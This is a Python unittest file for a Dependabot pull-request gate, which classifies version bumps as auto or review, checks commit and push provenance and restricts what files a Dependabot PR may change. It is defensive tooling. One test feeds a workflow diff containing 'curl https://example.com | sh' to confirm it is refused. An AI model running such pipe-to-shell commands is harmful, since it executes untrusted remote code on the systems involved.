"""The Dependabot class: the tier both lanes share, the commit check, and the
review activity's merge verdict.

The tier rules are the owner's decision recorded in ADR 0073: major means the
first numeric version component changes or, below 1.0, the second does; an
Actions update is `auto` only from the `actions`, `github` or `anthropics`
publisher; a red `ci-status` and anything unreadable are `review`. Commit
shapes are those of the REST pull-request commits API; the metadata block is
the one Dependabot writes into its commit message; the round marker is the one `merge_verdict` in babysit_dependabot.py reads.
"""

from __future__ import annotations

import base64
import json
import pathlib
import shutil
import subprocess
import sys
import unittest
from dataclasses import dataclass
from typing import Any

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))

import babysit_dependabot as dependabot

from tests.node_gate import needs_node

SHA = "d" * 40
ACTIONS_SHA = "e" * 40
HEAD = "f" * 40
OLD_HEAD = "a" * 40
IDENTITY = "agent-lanes[bot]"
NPM = "dependabot/npm_and_yarn/x-1.3.0"
ACTIONS = "dependabot/github_actions/actions/checkout-4.2.0"


def metadata(*updates: tuple[str, str | None, str]) -> str:
    lines = ["Bumps things.", "", "---", "updated-dependencies:"]
    for name, kind, version in updates:
        lines += [f"- dependency-name: {name}", f"  dependency-version: {version}"]
        lines += ["  dependency-type: direct:production"]
        if kind is not None:
            lines.append(f"  update-type: version-update:{kind}")
    lines += ["...", "", "Signed-off-by: dependabot[bot] <support@github.com>"]
    return "\n".join(lines)


@dataclass(frozen=True)
class _CommitSpec:
    sha: str = SHA
    name: str = "dependabot[bot]"
    email: str = "49699333+dependabot[bot]@users.noreply.github.com"
    committer: str = "noreply@github.com"
    verified: bool = True
    login: str | None = None
    parents: tuple[str, ...] = ()


def commit(message: str, **kwargs: Any) -> dict[str, Any]:
    spec = _CommitSpec(**kwargs)
    return {
        "sha": spec.sha,
        "parents": [{"sha": p} for p in spec.parents],
        "author": {"login": spec.login} if spec.login else None,
        "commit": {
            "message": message,
            "author": {"name": spec.name, "email": spec.email},
            "committer": {"name": "GitHub", "email": spec.committer},
            "verification": {"verified": spec.verified},
        },
    }


def security(subject: str, name: str, version: str) -> dict[str, Any]:
    """A security update's commit: its metadata carries no update-type."""
    body = metadata((name, None, version)).split("\n", 1)[1]
    return commit(f"{subject}\n{body}")


def tier(
    title: str, *, body: str = "", ref: str = NPM, ci: str = "success", commits=()
) -> dependabot.Classification:
    return dependabot.classify(
        title, body, ref, ci, dependabot.ClassifyContext(commits=list(commits))
    )


RUN_CLI = "melodic-software/ci-workflows/.github/actions/run-claude-cli"
OWN_REF = "dependabot/github_actions/first-party-actions-0a1b2c3d4e"
OWN = (("melodic-software/*",),)


def own(
    title: str, *, body: str = "", commits=(), globs=OWN
) -> dependabot.Classification:
    return dependabot.classify(
        title,
        body,
        OWN_REF,
        "success",
        dependabot.ClassifyContext(commits=list(commits), own=globs),
    )


def own_group(*lines: tuple[str, str, str]) -> tuple[str, str]:
    title = f"build: Bump the first-party-actions group across 1 directory with {len(lines)} updates"
    return title, "".join(f"Updates `{n}` from {a} to {b}\n" for n, a, b in lines)


class OwnReleases(unittest.TestCase):
    """The policy's `fastTrack.own`, as ci-workflows' automerge-dependabot gate
    reads it; vector for vector with dependency-classify.test.mjs."""

    def test_an_own_release_0x_minor_update_is_auto(self) -> None:
        other = RUN_CLI.replace("run-claude-cli", "select-model-credential")
        title, body = own_group(
            (RUN_CLI, "0.74.0", "0.75.0"), (other, "0.74.0", "0.75.0")
        )
        result = own(title, body=body)
        self.assertEqual((result.tier, result.reasons), ("auto", ()))
        self.assertIs(result.updates[0].major, False)
        commits = [commit(metadata((RUN_CLI, "semver-minor", "0.75.0")))]
        result = own(f"build: Bump {RUN_CLI} from 0.74.0 to 0.75.0", commits=commits)
        self.assertEqual(result.reasons, ())

    def test_an_own_release_patch_update_is_auto(self) -> None:
        commits = [commit(metadata((RUN_CLI, "semver-patch", "0.74.1")))]
        result = own(f"build: Bump {RUN_CLI} from 0.74.0 to 0.74.1", commits=commits)
        self.assertEqual(result.tier, "auto")

    def test_an_own_release_first_component_major_stays_review(self) -> None:
        title = f"build: Bump {RUN_CLI} from 0.75.0 to 1.0.0"
        self.assertEqual(own(title).reasons, (f"major:{RUN_CLI}",))
        commits = [commit(metadata((RUN_CLI, "semver-major", "1.0.0")))]
        self.assertEqual(own(title, commits=commits).reasons, (f"major:{RUN_CLI}",))

    def test_a_group_mixing_an_own_release_and_a_third_party_action_is_unchanged(
        self,
    ) -> None:
        title, body = own_group(
            (RUN_CLI, "0.74.0", "0.75.0"), ("someone/action", "1.0.0", "1.1.0")
        )
        self.assertEqual(
            own(title, body=body).reasons,
            (f"major:{RUN_CLI}", f"publisher:{RUN_CLI}", "publisher:someone/action"),
        )

    def test_with_no_policy_copy_or_no_fast_track_own_an_own_release_is_unchanged(
        self,
    ) -> None:
        title, body = own_group((RUN_CLI, "0.74.0", "0.75.0"))
        for globs in (
            (),
            (dependabot.own_globs(None),),
            (dependabot.own_globs({"fastTrack": {"own": "melodic-software/*"}}),),
            (("melodic-software/*",), ()),
        ):
            with self.subTest(globs=globs):
                result = own(title, body=body, globs=globs)
                self.assertEqual(result.tier, "review")
                self.assertIn(f"major:{RUN_CLI}", result.reasons)
                self.assertIn(f"publisher:{RUN_CLI}", result.reasons)

    def test_own_globs_reads_fast_track_own(self) -> None:
        policy = {"fastTrack": {"own": ["melodic-software/*"]}}
        self.assertEqual(dependabot.own_globs(policy), ("melodic-software/*",))
        for bad in (None, {}, {"fastTrack": []}, {"fastTrack": {"own": [""]}}):
            with self.subTest(policy=bad):
                self.assertEqual(dependabot.own_globs(bad), ())


class Classify(unittest.TestCase):
    def test_a_patch_or_1x_minor_update_is_auto(self) -> None:
        for title in (
            "bump x from 1.2.3 to 1.2.4",
            "build(deps): bump x from 1.2.0 to 1.3.0",
        ):
            with self.subTest(title=title):
                result = tier(title)
                self.assertEqual((result.tier, result.reasons), ("auto", ()))

    def test_a_quoted_scoped_npm_name_matches_the_title(self) -> None:
        message = metadata(('"@anthropic-ai/claude-code"', "semver-patch", "2.1.302"))
        result = tier(
            "build: Bump @anthropic-ai/claude-code from 2.1.301 to 2.1.302 in the npm-minor-patch group",
            commits=[commit(message)],
        )
        self.assertEqual((result.tier, result.reasons), ("auto", ()))

    def test_a_0x_minor_update_is_review(self) -> None:
        result = tier("Bump x from 0.3.1 to 0.4.0")
        self.assertEqual((result.tier, result.reasons), ("review", ("major:x",)))
        self.assertEqual(tier("Bump x from 0.3.1 to 0.3.2").tier, "auto")

    def test_a_major_update_is_review(self) -> None:
        result = tier("build(deps): bump x from 4.2.0 to 5.0.0")
        self.assertEqual(result.reasons, ("major:x",))

    def test_an_unreadable_title_or_version_is_review(self) -> None:
        self.assertEqual(tier("chore: tidy").reasons, ("unparsed-updates",))
        result = tier("bump x from 0a1b2c3d4e5f to 9f8e7d6c5b4a")
        self.assertEqual(result.reasons, ("unparsed-version:x",))

    def test_a_group_with_one_major_entry_is_review(self) -> None:
        body = (
            "Updates `actions/checkout` from 4.1.0 to 4.2.0\n"
            "Updates `actions/setup-node` from 6.0.0 to 7.0.0\n"
            "Updates `github/codeql-action` from 3.1.0 to 3.1.1\n"
        )
        result = tier(
            "build: Bump the vendor-actions group across 1 directory with 3 updates",
            body=body,
            ref=ACTIONS,
        )
        self.assertEqual(result.reasons, ("major:actions/setup-node",))

    def test_a_group_whose_lines_do_not_add_up_is_review(self) -> None:
        result = tier(
            "bump the g group with 3 updates", body="Updates `a` from 1.0.0 to 1.0.1\n"
        )
        self.assertEqual(result.reasons, ("unparsed-updates",))

    def test_an_actions_update_from_an_unlisted_publisher_is_review(self) -> None:
        self.assertEqual(
            tier("bump actions/checkout from 4.1.0 to 4.2.0", ref=ACTIONS).tier, "auto"
        )
        result = tier("bump someone/action from 1.0.0 to 1.1.0", ref=ACTIONS)
        self.assertEqual(result.reasons, ("publisher:someone/action",))
        self.assertEqual(tier("bump someone/pkg from 1.0.0 to 1.1.0").tier, "auto")

    def test_a_red_ci_status_is_review_and_a_running_one_is_not(self) -> None:
        for ci in sorted(dependabot.RED):
            with self.subTest(ci=ci):
                self.assertIn(
                    "ci-status-red", tier("bump x from 1.0.0 to 1.0.1", ci=ci).reasons
                )
        self.assertEqual(tier("bump x from 1.0.0 to 1.0.1", ci="pending").tier, "auto")

    def test_metadata_is_read_and_must_agree_with_the_title(self) -> None:
        minor = commit(metadata(("x", "semver-minor", "1.3.0")))
        self.assertEqual(
            tier("bump x from 1.2.0 to 1.3.0", commits=[minor]).tier, "auto"
        )
        self.assertEqual(tier("bump x", commits=[minor]).tier, "auto")
        major = commit(metadata(("x", "semver-major", "2.0.0")))
        self.assertEqual(tier("bump x", commits=[major]).reasons, ("major:x",))
        result = tier("bump x from 1.9.0 to 2.0.0", commits=[minor])
        self.assertEqual(result.tier, "review")
        self.assertIn("sources-disagree", result.reasons)
        other = commit(metadata(("y", "semver-patch", "1.0.1")))
        self.assertIn(
            "sources-disagree",
            tier("bump x from 1.0.0 to 1.0.1", commits=[other]).reasons,
        )

    def test_a_0x_minor_in_the_metadata_is_major(self) -> None:
        zero = commit(metadata(("x", "semver-minor", "0.4.0")))
        self.assertEqual(tier("bump x", commits=[zero]).reasons, ("major:x",))
        unknown = commit(metadata(("x", None, "1.3.0")))
        self.assertEqual(
            tier("bump x", commits=[unknown]).reasons, ("unparsed-version:x",)
        )

    def test_security_metadata_without_update_type_reads_the_commit_subject(
        self,
    ) -> None:
        title = "build: Bump fast-uri from 3.1.8 to 3.1.9 in /plugins/miro/server"
        result = tier(title, commits=[security(title, "fast-uri", "3.1.9")])
        self.assertEqual((result.tier, result.reasons), ("auto", ()))
        major = "bump x from 1.9.0 to 2.0.0"
        result = tier(major, commits=[security(major, "x", "2.0.0")])
        self.assertEqual(result.reasons, ("major:x",))

    def test_an_edited_title_cannot_hide_a_major_jump(self) -> None:
        signed = security("bump x from 1.9.0 to 2.0.0", "x", "2.0.0")
        for title in (
            "bump x from 2.0.0 to 2.0.0",
            "chore: please do not bump x from 2.0.0 to 2.0.0",
        ):
            with self.subTest(title=title):
                result = tier(title, commits=[signed])
                self.assertEqual(result.tier, "review")
                self.assertIn("major:x", result.reasons)

    def test_the_subject_fallback_keeps_the_0x_rule(self) -> None:
        zero = "bump x from 0.3.1 to 0.4.0"
        self.assertEqual(
            tier(zero, commits=[security(zero, "x", "0.4.0")]).reasons, ("major:x",)
        )
        patch = "bump x from 0.3.1 to 0.3.2"
        self.assertEqual(
            tier(patch, commits=[security(patch, "x", "0.3.2")]).tier, "auto"
        )

    def test_the_subject_fallback_needs_the_same_package_and_version(self) -> None:
        subject = "bump x from 1.0.0 to 1.0.1"
        result = tier(subject, commits=[security(subject, "y", "1.0.1")])
        self.assertIn("unparsed-version:y", result.reasons)
        self.assertIn("sources-disagree", result.reasons)
        result = tier(subject, commits=[security(subject, "x", "1.0.2")])
        self.assertEqual(result.tier, "review")
        self.assertIn("unparsed-version:x", result.reasons)

    def test_metadata_with_no_version_holds(self) -> None:
        message = (
            "bump x from 9.0.0 to 9.0.1\n\n---\nupdated-dependencies:\n"
            "- dependency-name: x\n  dependency-type: indirect\n...\n"
        )
        result = tier("bump x from 9.0.0 to 9.0.1", commits=[commit(message)])
        self.assertIn("unparsed-version:x", result.reasons)

    def test_a_subject_not_opening_with_bump_holds(self) -> None:
        subject = "chore: please do not bump x from 1.0.0 to 1.0.1"
        result = tier(subject, commits=[security(subject, "x", "1.0.1")])
        self.assertIn("unparsed-version:x", result.reasons)

    def test_a_group_subject_never_fills_a_missing_update_type(self) -> None:
        group = "bump the g group with 1 update"
        result = tier(
            group,
            body="Updates `a` from 1.0.0 to 1.0.1\n",
            commits=[security(group, "a", "1.0.1")],
        )
        self.assertIn("unparsed-version:a", result.reasons)

    def test_an_unreadable_subject_version_still_holds(self) -> None:
        subject = "bump x from 0a1b2c3d4e5f to 9f8e7d6c5b4a"
        result = tier(subject, commits=[security(subject, "x", "9f8e7d6c5b4a")])
        self.assertIn("unparsed-version:x", result.reasons)

    def test_real_group_metadata_and_body_agree(self) -> None:
        message = metadata(
            ("actions/create-github-app-token", "semver-minor", "3.3.0"),
            ("actions/setup-node", "semver-minor", "7.1.0"),
            ("anthropics/claude-code-action", "semver-patch", "1.0.248"),
        )
        body = (
            "Updates `actions/create-github-app-token` from 3.2.0 to 3.3.0\n"
            "Updates `actions/setup-node` from 7.0.0 to 7.1.0\n"
            "Updates `anthropics/claude-code-action` from 1.0.247 to 1.0.248\n"
        )
        result = tier(
            "build: Bump the vendor-actions group across 1 directory with 3 updates",
            body=body,
            ref=ACTIONS,
            commits=[commit(message)],
        )
        self.assertEqual((result.tier, len(result.updates)), ("auto", 3))


class Commits(unittest.TestCase):
    MESSAGE = metadata(("x", "semver-minor", "1.3.0"))

    def test_a_commit_not_dependabots_is_refused(self) -> None:
        cases = {
            "commit-unverified": commit(self.MESSAGE, verified=False),
            "commit-not-committed-by-github": commit(
                self.MESSAGE, committer="me@example.com"
            ),
            "commit-not-dependabot": commit(
                "fix: tweak", name="octocat", email="o@example.com"
            ),
        }
        for reason, other in cases.items():
            with self.subTest(reason=reason):
                refusal = dependabot.commits_refusal([commit(self.MESSAGE), other])
                self.assertEqual(refusal, f"{reason}:{SHA[:12]}")
        self.assertIsNone(dependabot.commits_refusal([commit(self.MESSAGE)]))
        self.assertEqual(dependabot.commits_refusal([]), "commits-missing")

    def test_a_github_actions_commit_is_refused(self) -> None:
        actions = commit(
            "chore(plugins): release bump for Dependabot update [dependabot skip]",
            sha=ACTIONS_SHA,
            name="github-actions[bot]",
            email="41898282+github-actions[bot]@users.noreply.github.com",
        )
        for lane in (None, IDENTITY):
            with self.subTest(lane=lane):
                self.assertEqual(
                    dependabot.commit_refusal(actions, lane),
                    f"commit-not-dependabot:{ACTIONS_SHA[:12]}",
                )

    def test_a_lanes_app_fix_commit_counts_only_for_a_reviewed_pr(self) -> None:
        fix = commit(
            "fix: adapt to the new API [dependabot skip]",
            name="agent-lanes[bot]",
            email="1+agent-lanes[bot]@users.noreply.github.com",
            login=IDENTITY,
        )
        self.assertEqual(
            dependabot.commit_refusal(fix),
            f"commit-not-dependabot:{SHA[:12]}",
        )
        self.assertIsNone(dependabot.commit_refusal(fix, IDENTITY))
        unmarked = {**fix, "commit": {**fix["commit"], "message": "fix: adapt"}}
        self.assertIsNotNone(dependabot.commit_refusal(unmarked, IDENTITY))


def marker(
    head: str = HEAD,
    verdict: str = "merge",
    *,
    login: str = IDENTITY,
    kind: str = "Bot",
    at: str = "2026-10-16T12:00:00Z",
) -> dict[str, Any]:
    return {
        "id": 1,
        "created_at": at,
        "user": {"login": login, "type": kind},
        "body": (
            f"<!-- pr-unblock:review-dependency-round head={head} "
            f"verdict={verdict} run=123-1 -->\nThe review found the bump safe."
        ),
    }


def review_only_policy(*entries: dict[str, str]) -> dict[str, Any]:
    return {
        "autoMerge": {
            "reviewOnly": [
                {
                    "repository": "melodic-software/claude-code-plugins",
                    "ecosystem": "npm",
                    "directory": "/",
                    "dependency": "@anthropic-ai/claude-code",
                    "reviewed": "2026-10-17",
                    "basis": "runs with a secret",
                    "control": "docs/x.md#control",
                    **entry,
                }
                for entry in entries
            ]
        }
    }


class ReviewOnly(unittest.TestCase):
    """`autoMerge.reviewOnly` in the standards Dependabot policy: a listed
    dependency is review whatever its version change; an unreadable policy
    sends every update to review."""

    REPO = "melodic-software/claude-code-plugins"
    ROOT = "dependabot/npm_and_yarn/npm-minor-patch-ba695db9ca"
    UPDATES = (
        dependabot.Update("@anthropic-ai/claude-code", False),
        dependabot.Update("@biomejs/biome", False),
    )

    def reasons(
        self,
        policy: Any,
        head_ref: str = ROOT,
        paths: list[str] | None = None,
    ) -> tuple[str, ...]:
        return dependabot.review_only(
            policy,
            self.REPO,
            head_ref,
            self.UPDATES,
            ["package.json", "package-lock.json"] if paths is None else paths,
        )

    def test_a_listed_dependency_is_review_only(self) -> None:
        self.assertEqual(
            self.reasons(
                review_only_policy(
                    {}, {"repository": "Melodic-Software/Claude-Code-Plugins"}
                )
            ),
            ("review-only:@anthropic-ai/claude-code",),
        )

    def test_each_branch_ecosystem_maps_to_its_dependabot_yml_spelling(self) -> None:
        for segment, ecosystem in (
            ("npm_and_yarn", "npm"),
            ("pip", "pip"),
            ("github_actions", "github-actions"),
        ):
            with self.subTest(segment=segment):
                policy = review_only_policy({"ecosystem": ecosystem})
                self.assertEqual(
                    self.reasons(policy, f"dependabot/{segment}/x-1.0.1"),
                    ("review-only:@anthropic-ai/claude-code",),
                )

    def test_another_repo_ecosystem_directory_or_dependency_does_not_match(
        self,
    ) -> None:
        for fields in (
            {"repository": "melodic-software/standards"},
            {"ecosystem": "pip"},
            {"directory": "/plugins/miro/server"},
            {"dependency": "@playwright/cli"},
        ):
            with self.subTest(fields=fields):
                self.assertEqual(self.reasons(review_only_policy(fields)), ())

    def test_the_directory_is_the_changed_paths_folder(self) -> None:
        policy = review_only_policy({"directory": "/plugins/miro/server"})
        miro = [
            "plugins/miro/server/package.json",
            "plugins/miro/server/package-lock.json",
        ]
        self.assertEqual(
            self.reasons(policy, paths=miro), ("review-only:@anthropic-ai/claude-code",)
        )
        self.assertEqual(self.reasons(review_only_policy({}), paths=miro), ())

    ACTIONS = "dependabot/github_actions/actions/checkout-4.2.0"

    def test_a_root_github_actions_entry_covers_workflow_and_actions_files(
        self,
    ) -> None:
        policy = review_only_policy({"ecosystem": "github-actions"})
        for path in (
            ".github/workflows/claude.yml",
            ".github/actions/setup/action.yml",
        ):
            with self.subTest(path=path):
                self.assertEqual(
                    self.reasons(policy, self.ACTIONS, [path]),
                    ("review-only:@anthropic-ai/claude-code",),
                )
        self.assertEqual(
            self.reasons(policy, self.ACTIONS, ["plugins/x/action.yml"]), ()
        )

    def test_a_github_actions_entry_for_a_folder_covers_the_action_file_there(
        self,
    ) -> None:
        policy = review_only_policy(
            {"ecosystem": "github-actions", "directory": "/plugins/x"}
        )
        self.assertEqual(
            self.reasons(policy, self.ACTIONS, ["plugins/x/action.yml"]),
            ("review-only:@anthropic-ai/claude-code",),
        )
        self.assertEqual(
            self.reasons(policy, self.ACTIONS, [".github/workflows/claude.yml"]), ()
        )

    def test_a_directory_glob_matches_the_changed_paths_folder(self) -> None:
        policy = review_only_policy({"directory": "/plugins/*/server"})
        self.assertEqual(
            self.reasons(policy, paths=["plugins/miro/server/package.json"]),
            ("review-only:@anthropic-ai/claude-code",),
        )

    def test_unread_paths_match_any_directory(self) -> None:
        policy = review_only_policy({"directory": "/plugins/miro/server"})
        self.assertEqual(
            dependabot.review_only(policy, self.REPO, self.ROOT, self.UPDATES, None),
            ("review-only:@anthropic-ai/claude-code",),
        )

    def test_an_unreadable_policy_is_review(self) -> None:
        for policy in (
            None,
            [],
            {},
            {"autoMerge": {}},
            {"autoMerge": {"reviewOnly": {}}},
            {"autoMerge": {"reviewOnly": [{"dependency": "x"}]}},
        ):
            with self.subTest(policy=policy):
                self.assertEqual(
                    self.reasons(policy), ("dependabot-policy-unreadable",)
                )

    def test_an_empty_list_lists_nothing(self) -> None:
        self.assertEqual(self.reasons({"autoMerge": {"reviewOnly": []}}), ())


class MergeVerdict(unittest.TestCase):
    def verdict(self, *comments: dict[str, Any]) -> tuple[str | None, str | None]:
        return dependabot.merge_verdict(list(comments), IDENTITY, HEAD)

    def test_a_merge_marker_at_the_current_head_approves(self) -> None:
        self.assertEqual(self.verdict(marker()), ("123-1", None))

    def test_a_marker_at_an_old_head_does_not(self) -> None:
        self.assertEqual(
            self.verdict(marker(OLD_HEAD)), (None, "review-verdict-head-moved")
        )

    def test_a_marker_by_anyone_but_the_lanes_app_is_ignored(self) -> None:
        for login, kind in (
            ("maintainer", "User"),
            ("other-app[bot]", "Bot"),
            (IDENTITY, "User"),
        ):
            with self.subTest(login=login, kind=kind):
                self.assertEqual(
                    self.verdict(marker(login=login, kind=kind)),
                    (None, "review-verdict-missing"),
                )

    def test_a_verdict_other_than_merge_does_not(self) -> None:
        for verdict in ("fix", "close", "escalate"):
            with self.subTest(verdict=verdict):
                self.assertEqual(
                    self.verdict(marker(verdict=verdict)),
                    (None, f"review-verdict:{verdict}"),
                )

    def test_the_newest_lanes_app_marker_decides(self) -> None:
        older = marker(at="2026-10-16T10:00:00Z")
        newer = marker(verdict="escalate", at="2026-10-16T11:00:00Z")
        self.assertEqual(self.verdict(older, newer), (None, "review-verdict:escalate"))
        forged = marker(login="maintainer", kind="User", at="2026-10-16T13:00:00Z")
        self.assertEqual(self.verdict(older, forged), ("123-1", None))


class IsDependabot(unittest.TestCase):
    def test_every_login_form_the_code_sees(self) -> None:
        for login in (
            "app/dependabot",
            "dependabot[bot]",
            "dependabot",
            "Dependabot[bot]",
        ):
            self.assertTrue(dependabot.is_dependabot(login), login)
        for login in ("dependabot-preview[bot]", "renovate[bot]", "", None):
            self.assertFalse(dependabot.is_dependabot(login), login)


CONFIG = """\
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    groups:
      vendor-actions:
        patterns:
          - actions/*
  - package-ecosystem: npm
    directory: "/plugins/miro/server"
  - package-ecosystem: pip
    directories:
      - /plugins/speech
      - "/.github" # the CI toolchain
"""
CONFIG_PAIRS = dependabot.parse_config(CONFIG)
PIN = (
    "@@ -10,7 +10,7 @@ jobs:\n"
    "       - name: Check out\n"
    "-        uses: actions/checkout@" + "1" * 40 + " # v4.1.0\n"
    "+        uses: actions/checkout@" + "2" * 40 + " # v4.2.0\n"
    "         with:\n"
)


def changed(
    path: str, patch: str | None = None, previous: str | None = None
) -> dict[str, Any]:
    entry: dict[str, Any] = {"filename": path, "status": "modified"}
    if patch is not None:
        entry["patch"] = patch
    if previous:
        entry["previous_filename"] = previous
    return entry


class Content(unittest.TestCase):
    """A Dependabot pull request may change only what `.github/dependabot.yml`
    lets Dependabot change: covered manifests and lock files, and workflow or
    action files whose diff only repins `uses:` lines."""

    def refusal(
        self, *files: dict[str, Any], extra: tuple[str, ...] = ()
    ) -> str | None:
        return dependabot.content_refusal(list(files), CONFIG_PAIRS, extra)

    def test_the_config_reads_every_ecosystem_and_directory(self) -> None:
        self.assertEqual(
            CONFIG_PAIRS,
            [
                ("github-actions", "/"),
                ("npm", "/plugins/miro/server"),
                ("pip", "/plugins/speech"),
                ("pip", "/.github"),
            ],
        )
        self.assertIsNone(dependabot.parse_config("version: 2\n"))

    def test_a_directories_glob_keeps_star_and_question_in_one_segment(self) -> None:
        cases = [
            ("plugins/x/scripts/package.json", "/plugins/*/scripts", True),
            ("plugins/x/extra/scripts/package.json", "/plugins/*/scripts", False),
            ("lib-a/package.json", "/lib-*", True),
            ("lib-a/b/package.json", "/lib-*", False),
            ("lib-ab/package.json", "/lib-?b", True),
            ("lib-a/b/package.json", "/lib-?/b", True),
            ("lib-/b/package.json", "/lib-?/b", False),
            ("package.json", "**/*", True),
            ("a/b/c/package.json", "**/*", True),
            ("plugins/x/y/scripts/package.json", "/plugins/**/scripts", True),
            ("plugins/scripts/package.json", "/plugins/**/scripts", True),
            ("plugins.x/package.json", "/plugins?x", True),
            ("pluginsQx/package.json", "/plugins.x", False),
        ]
        for path, directory, covered in cases:
            with self.subTest(path=path, directory=directory):
                refusal = dependabot.content_refusal(
                    [changed(path)], [("npm", directory)]
                )
                self.assertEqual(refusal is None, covered)

    def test_covered_manifests_and_lock_files_pass(self) -> None:
        self.assertIsNone(
            self.refusal(
                changed("plugins/miro/server/package-lock.json"),
                changed("plugins/miro/server/package.json", "@@ -1 +1 @@\n-a\n+b\n"),
                changed("plugins/speech/requirements.txt"),
                changed(".github/requirements-ci.txt"),
            )
        )

    def test_a_manifest_outside_a_covered_directory_is_refused(self) -> None:
        for path in (
            "package.json",
            "plugins/other/requirements.txt",
            "plugins/miro/server/src/package.json",
        ):
            with self.subTest(path=path):
                self.assertEqual(
                    self.refusal(changed(path)), f"dependabot-content:{path}"
                )

    def test_a_non_manifest_file_is_refused(self) -> None:
        self.assertEqual(
            self.refusal(
                changed("plugins/miro/server/package.json"), changed("scripts/x.sh")
            ),
            "dependabot-content:scripts/x.sh",
        )
        self.assertEqual(
            self.refusal(
                changed(
                    "plugins/speech/requirements.txt", previous="plugins/speech/run.py"
                )
            ),
            "dependabot-content:plugins/speech/run.py",
        )

    def test_a_uses_pin_only_workflow_diff_passes(self) -> None:
        for path in (".github/workflows/ci.yml", ".github/actions/setup/action.yaml"):
            with self.subTest(path=path):
                self.assertIsNone(self.refusal(changed(path, PIN)))

    def test_a_workflow_diff_changing_a_run_line_is_refused(self) -> None:
        patch = (
            PIN + "-        run: echo hi\n+        run: curl https://example.com | sh\n"
        )
        self.assertEqual(
            self.refusal(changed(".github/workflows/ci.yml", patch)),
            "dependabot-content:.github/workflows/ci.yml",
        )
        self.assertIsNotNone(self.refusal(changed(".github/workflows/ci.yml")))
        self.assertIsNotNone(self.refusal(changed(".github/scripts/x.yml", PIN)))

    def test_paths_another_checked_commit_touched_pass(self) -> None:
        self.assertIsNone(
            self.refusal(
                changed("plugins/miro/CHANGELOG.md"),
                extra=("plugins/miro/CHANGELOG.md",),
            )
        )


def push(
    kind: str, after: str, login: str = "dependabot[bot]", before: str = "0" * 40
) -> dict[str, Any]:
    return {
        "activity_type": kind,
        "before": before,
        "after": after,
        "actor": {"login": login, "type": "Bot"},
    }


_D, _D2, _B, _A, _X, _ZERO = "d" * 40, "c" * 40, "e" * 40, "f" * 40, "9" * 40, "0" * 40
PUSH_VECTORS: list[dict[str, Any]] = [
    {
        "why": "Dependabot's own branch",
        "commits": [(_D, "dependabot", ())],
        "pushes": [("branch_creation", "dependabot", _ZERO, _D)],
        "want": None,
    },
    {
        "why": "a lanes App fix on top, pushed by the App",
        "commits": [(_D, "dependabot", ()), (_A, "lane", (_D,))],
        "pushes": [
            ("push", "lane", _D, _A),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": None,
    },
    {
        "why": "a lanes App push carrying a Dependabot-authored commit under its tip",
        "commits": [
            (_D, "dependabot", ()),
            (_D2, "dependabot", (_D,)),
            (_A, "lane", (_D2,)),
        ],
        "pushes": [
            ("push", "lane", _D, _A),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": "pushed-by:agent-lanes[bot]",
    },
    {
        "why": "a lanes App push carrying a github-actions[bot] commit under its tip",
        "commits": [
            (_D, "dependabot", ()),
            (_B, "actions", (_D,)),
            (_A, "lane", (_B,)),
        ],
        "pushes": [
            ("push", "lane", _D, _A),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": "pushed-by:agent-lanes[bot]",
    },
    {
        "why": "a github-actions[bot] commit, pushed by github-actions[bot]",
        "commits": [(_D, "dependabot", ()), (_B, "actions", (_D,))],
        "pushes": [
            ("push", "actions", _D, _B),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": "pushed-by:github-actions[bot]",
    },
    {
        "why": "a github-actions[bot] push carrying a Dependabot-authored commit",
        "commits": [
            (_D, "dependabot", ()),
            (_D2, "dependabot", (_D,)),
            (_B, "actions", (_D2,)),
        ],
        "pushes": [
            ("push", "actions", _D, _B),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": "pushed-by:github-actions[bot]",
    },
    {
        "why": "a Dependabot push carrying a lanes App commit",
        "commits": [(_D, "dependabot", ()), (_A, "lane", (_D,))],
        "pushes": [
            ("push", "dependabot", _D, _A),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": "pushed-by:dependabot[bot]",
    },
    {
        "why": "a lanes App force push that rewrote Dependabot's commit",
        "commits": [(_D2, "dependabot", ()), (_A, "lane", (_D2,))],
        "pushes": [
            ("force_push", "lane", _D, _A),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": "pushed-by:agent-lanes[bot]",
    },
    {
        "why": "a push by a person",
        "commits": [(_D, "dependabot", ()), (_X, "other", (_D,))],
        "pushes": [
            ("push", "person", _D, _X),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": "pushed-by:maintainer",
    },
    {
        "why": "a history that misses the push bringing a commit",
        "commits": [
            (_D, "dependabot", ()),
            (_D2, "dependabot", (_D,)),
            (_A, "lane", (_D2,)),
        ],
        "pushes": [
            ("push", "lane", _D2, _A),
            ("branch_creation", "dependabot", _ZERO, _D),
        ],
        "want": "push-history-incomplete",
    },
    {
        "why": "a history whose newest push is not the head",
        "commits": [(_D, "dependabot", ()), (_A, "lane", (_D,))],
        "pushes": [("branch_creation", "dependabot", _ZERO, _D)],
        "head": _A,
        "want": "push-history-incomplete",
    },
]
_PUSHERS = {
    "dependabot": "dependabot[bot]",
    "actions": "github-actions[bot]",
    "lane": IDENTITY,
    "person": "maintainer",
}


def _vector_commit(sha: str, author: str, parents: tuple[str, ...]) -> dict[str, Any]:
    if author == "dependabot":
        return commit("x", sha=sha, parents=parents)
    if author == "actions":
        return commit(
            "bump [dependabot skip]",
            sha=sha,
            name="github-actions[bot]",
            email="41898282+github-actions[bot]@users.noreply.github.com",
            parents=parents,
        )
    login = IDENTITY if author == "lane" else "maintainer"
    return commit("fix", sha=sha, name="x", email="x@x", login=login, parents=parents)


class Pushes(unittest.TestCase):
    """Who pushed each update of the head branch, back to Dependabot's newest
    rewrite of it: a commit's author is text anyone can write; the pusher is
    not."""

    ACTIONS_COMMIT = commit(
        "chore(plugins): release bump [dependabot skip]",
        sha=ACTIONS_SHA,
        name="github-actions[bot]",
        email="41898282+github-actions[bot]@users.noreply.github.com",
    )

    def test_dependabots_own_pushes_pass(self) -> None:
        history = [push("force_push", HEAD), push("branch_creation", OLD_HEAD)]
        self.assertIsNone(
            dependabot.push_refusal(history, HEAD, [commit("x", sha=HEAD)])
        )

    def test_a_push_by_anyone_else_is_refused(self) -> None:
